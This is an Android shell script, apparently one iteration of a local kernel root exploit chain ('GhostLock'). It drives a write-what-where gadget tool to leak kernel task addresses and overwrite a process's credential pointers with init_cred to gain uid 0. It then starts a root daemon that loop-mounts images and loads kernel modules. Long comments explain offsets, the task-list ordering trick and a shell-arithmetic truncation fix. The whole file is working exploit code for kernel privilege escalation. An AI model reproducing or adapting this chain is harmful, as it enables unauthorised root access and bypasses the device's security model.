#!/system/bin/sh
# chain21.sh ！ GhostLock root chain v10 (device side, ONE adb shell).
#
# v10 adds THE DECISIVE DIAGNOSTIC: a comm-verifiable swap test. Four full
# chains (chain8 a1t1/a1t2, chain9 a2t1/a3t1/a3t2) reached the swap with
# everything verified (comm y7sNNN, runtime init_cred, full-width L, staged
# right=0 left=L, trigger rc=0) and getuid never flipped. Readback of a
# task cred field is structurally impossible (the erase always clobbers
# X+8), so instead: write via a swap-class erase to the COMM area (readable
# by the proven check-class gadget!) and read it back.
#   swap-test:  X = init_cred(runtime),  L = VERIFY-addr (= main+0x7D8)
#   readback:   X = VERIFY-addr,        L = boot_id slot (check class)
#   payload == credread payload  => swap-class erase WRITES (then the cred
#                                   fields would have to be wrong - absurd)
#   payload == comm-check bytes  => swap-class erase SILENTLY MISSES
#
# v9: swap BOTH cred-pointer fields of the leaked task (main+0x640 from the
# [target] "real_cred=" field AND main+0x800 from its " cred=" field, both
# full-width from the tool log). v8 wrote only +0x640 (the morning-proven
# offset) with a clean erase and yet getuid never flipped; the night note
# "+0x800 also does not work" was measured in the TRUNCATION era and is
# therefore invalid. Writing both settles which field getuid reads ！ and
# whichever it is, the daemon must come up.
#
# v8 FIX (20261128 08:40): reorder ！ sleep BEFORE the keeper. On this vendor
# kernel pthread_create threads DO NOT enter init_task.tasks (measured 2x in
# G4-ROOT-ROUTE ′2, reconfirmed 3x tonight: the comm self-check read the
# chain script own "sleep" task as the tail in a1t1/a2t1/a2t2). The leak
# therefore names the newest PROCESS: launch order sleep-then-keeper makes
# the KEEPER MAIN the tail (comm y7s<pid> passes the check; the swap targets
# its real_cred= field -> main polls getuid, flips, runs the daemon).
# The morning 4x manual successes had exactly this shape (keeper newest).
# Usage: chain21.sh <tag>   (tag = unique per attempt, e.g. a1t1)
#
# ROOT-CAUSE FIX (device owner 519b5d78, 20261128 08:10): /system/bin/sh on
# Android is mksh and its $(( )) is 32-BIT SIGNED arithmetic. Every chain
# script that computed a 64-bit kernel address on-device (node +/- delta)
# TRUNCATED it to the low 32 bits and the erase then wrote to unmapped low
# memory -> deterministic panic at the check/swap staging. Proof:
# dumps/chain6-att1/c6_a1t1.marks ！ node=0xffffffe157fed288 (full width,
# leak fine) but "swap L=0x57fed3c0" (truncated). This explains all 8
# chain5/chain6 panics tonight AND every historical scripted failure
# (auto_root/chain4 "no result" rounds); the morning 4x successes were
# manual full-width commands.
# FIX: ZERO shell arithmetic ！ every 64-bit operand is grep'd verbatim from
# the tool's own full-width log lines:
#   comm-check target  <- the keeper's "VERIFY comm: --wptr <0x...>" hint
#   swap target        <- the keeper's "[target] ... real_cred=<0x...>" line
#                         (= task+0x640, full width, exactly the swap target)
#   init_cred          <- the credread staging's own gadget payload string
# (static init_cred+slide was verified EQUAL to the runtime payload:
#  0xffffff8009e0bfb8 + slide 0xe30200000 = 0xffffff8e3a00bfb8 ！ the
#  constant was never wrong; only the shell arithmetic was.)
NS=y7sf
D=/data/local/tmp
TAG=${1:-x}
cd $D || exit 1
mark() { echo "$(date +%H:%M:%S) [$TAG] $*" >> $D/c21_$TAG.marks; sync; }

mark "chain21 start"
setprop debug.$NS.cmd -
setprop debug.$NS.meta -
setprop debug.$NS.daemon -

# 1) quiet period FIRST, keeper SECOND ！ launch order decides the leak!
#    Threads (pthread_create) do NOT enter init_task.tasks on this vendor
#    kernel, so the tail at leak time is the newest PROCESS: if the script
#    spawned anything after the keeper (like the old `sleep 55` below the
#    launch), that task displaced the keeper and the comm check read
#    "sleep\0" three times (a1t1/a2t1/a2t2, dumps/chain7-att*). With the
#    sleep forked FIRST, the keeper main (comm "y7s<pid>") is the newest
#    process -> the leak names IT -> the swap writes its task+0x640 ->
#    main polls getuid, flips and runs the daemon. This is exactly the
#    shape of the morning 4x manual successes.
sleep 55 &
SLEEPPID=$!
mark "quiet sleep forked (this task is the pre-keeper tail placeholder)"
# 1) keeper: *(boot_id .data) = &init_task.tasks.prev  ->  tasks.tail node
#    (morning-proven leak; addresses are literals, no arithmetic involved)
nohup ./g4y7s_w32 --keeper --uid0 --ns $NS --act --fork-after 1200 \
      --wptr 0xffffff8009dfc250 0xffffff8009eaa630 --log $D/c21_$TAG.keep.log \
      >/dev/null 2>&1 &
mark "keeper launched"
# the sleep from above covers the keeper staging window (~15-45 s): any task
# created between the trigger and the keeper's gadget read (120 ms) would
# displace the tail; the script forks nothing here. Wait ONLY for the sleep
# (a bare `wait` would also wait for the never-exiting keeper).
wait $SLEEPPID
node=
i=0
while [ $i -lt 15 ]; do
    node=$(grep -o 'node=0x[0-9a-f]*' c21_$TAG.keep.log 2>/dev/null | tail -1 | cut -d= -f2)
    [ -n "$node" ] && break
    sleep 3
    i=$((i + 1))
done
mark "node=$node"
[ -z "$node" ] && { echo "FAIL no-node"; exit 2; }

# 3) v17: the runtime init_cred read staging is DROPPED: chain6-att1 proved
#    static init_cred + slide == the runtime payload bit-for-bit, so the
#    static form writes the same value with one staging less. 3 stagings
#    total: leak + swap1 + swap2.
cred=0xffffff8009e0bfb8

# 4) swap: *(task+0x640) = <runtime init_cred>, both --raw. L is grep'd from
#    the keeper's [target] line (full width; the tool labels it real_cred ！
#    on this vendor kernel +0x640 is the cred that flips getuid, the tool's
#    own +0x800 label is wrong ！ G4-ROOT-ROUTE ′3). Collateral:
#    init_cred+8 (gid) = target (morning-proven harmless).
L=$(grep -o 'real_cred=0x[0-9a-f]*' c21_$TAG.keep.log | tail -1 | cut -d= -f2)
mark "swap L=$L X=$cred"
case "$L" in
0xffffff*) ;;
*) echo "FAIL no-L $L"; exit 6;;
esac

./g4y7s_w32 --wptr $cred $L --rawl --log $D/c21_$TAG.swap.log > $D/c21_$TAG.swap.out 2>&1
mark "swap1 fired (+0x640)"
KPID=$(grep -o "comm set to y7s[0-9]*" c21_$TAG.keep.log | tail -1 | grep -o "[0-9]*$")
KPID=${KPID#y7s}
mark "kpid=$KPID status-after-swap1:"
grep -E "^(Name|State|Uid|Gid|CapPrm|CapEff)" /proc/$KPID/status >> $D/c21_$TAG.marks 2>&1
sync

# 4b) second swap: the OTHER cred-pointer field (+0x800, the " cred=" field
#     of the same [target] line, full width). v8 wrote only +0x640 with a
#     clean erase and getuid never flipped; the historical "+0x800 does not
#     work" was measured with truncated addresses (invalid). Whichever
#     field getuid actually reads, one of the two writes must flip it.
#     Collateral: init_cred+8 (gid) = target ！ same benign slot as swap1.
L2=$(grep -o ' cred=0x[0-9a-f]*' c21_$TAG.keep.log | tail -1 | tr -d ' ' | cut -d= -f2)
mark "swap2 L2=$L2 X=$cred"
case "$L2" in
0xffffff*) ;;
*) echo "FAIL no-L2 $L2"; exit 8;;
esac
./g4y7s_w32 --wptr $cred $L2 --rawl --log $D/c21_$TAG.swap2.log > $D/c21_$TAG.swap2.out 2>&1
mark "swap2 fired (+0x800)"
mark "status-after-swap2:"
grep -E "^(Name|State|Uid|Gid|CapPrm|CapEff)" /proc/$KPID/status >> $D/c21_$TAG.marks 2>&1
sync
# v21: the property-reply channel is dead (proven) and the daemon lives in a
# short window before the system reaps it - do NOT wait 51s. 3s settle, then
# judge by /proc and drive the blind bisect IMMEDIATELY.
sleep 3
d=$(getprop debug.$NS.daemon)
mark "daemon-prop=$d"
[ "$d" != "i7rootd" ] && {
    # v20: judge ROOT via the KNOWN keeper pid /proc directly. ps -A failed to
    # list the renamed leader (a3t1) while /proc showed Name=i7rootd Uid=0.
    if [ -r /proc/$KPID/status ]; then
        KNAME=$(grep "^Name" /proc/$KPID/status | awk "{print \$2}")
        KUID=$(grep "^Uid" /proc/$KPID/status | awk "{print \$2}")
        mark "verdict-by-proc name=$KNAME uid=$KUID"
        if [ "$KNAME" != "i7rootd" ] || [ "$KUID" != "0" ]; then
            echo "FAIL no-daemon d=$d name=$KNAME uid=$KUID"; exit 4
        fi
    else
        echo "FAIL no-daemon d=$d (keeper gone)"; exit 4
    fi
}
echo "ROOTED"
mark "ROOTED"

# 5) v19 BLIND BISCECT: the daemon READS .cmd fine (shared memory); only its
#    property-set REPLIES are broken. Commands with filesystem evidence work:
#    loopmount -> /proc/mounts, insmod -> /proc/modules. Drive hello0 first.
bcmd() { setprop debug.$NS.cmd "$1"; sleep 5; }
mark "blind bisect: hello0"
bcmd "loopmount /data/media/0/hello0.img /dev/p0 ext2 #b1"
grep " /dev/p0 " /proc/mounts >> $D/c21_$TAG.marks 2>&1
P0=$(grep -c " /dev/p0 " /proc/mounts)
mark "p0-mounted=$P0"
bcmd "insmod /dev/p0/hello0.ko #b2"
grep hello /proc/modules >> $D/c21_$TAG.marks 2>&1
HELLO=$(grep -c hello /proc/modules)
mark "modules-hello=$HELLO"
echo "BISECT0 mounts=$P0 modules=$HELLO"
mark "blind bisect: hello1s"
bcmd "loopmount /data/media/0/hello1s.img /dev/p1 ext2 #b3"
grep " /dev/p1 " /proc/mounts >> $D/c21_$TAG.marks 2>&1
P1=$(grep -c " /dev/p1 " /proc/mounts)
mark "p1-mounted=$P1"
bcmd "insmod /dev/p1/hello1.ko #b4"
grep hello /proc/modules >> $D/c21_$TAG.marks 2>&1
HELLO1=$(grep -c hello /proc/modules)
mark "modules-after-hello1s=$HELLO1"
echo "BISECT1 mounts=$P1 modules=$HELLO1"
echo "BISECT-SUMMARY p0=$P0 hello=$HELLO p1=$P1 modules=$HELLO1"
sync
# capture property/avc evidence from the logs (shell-readable, post-leak: safe)
logcat -d -b all 2>/dev/null | grep -iE "avc.*propert|propert.*avc|denied.*propert|propert.*denied|Property service" | tail -20 >> $D/c21_$TAG.marks 2>&1
sync

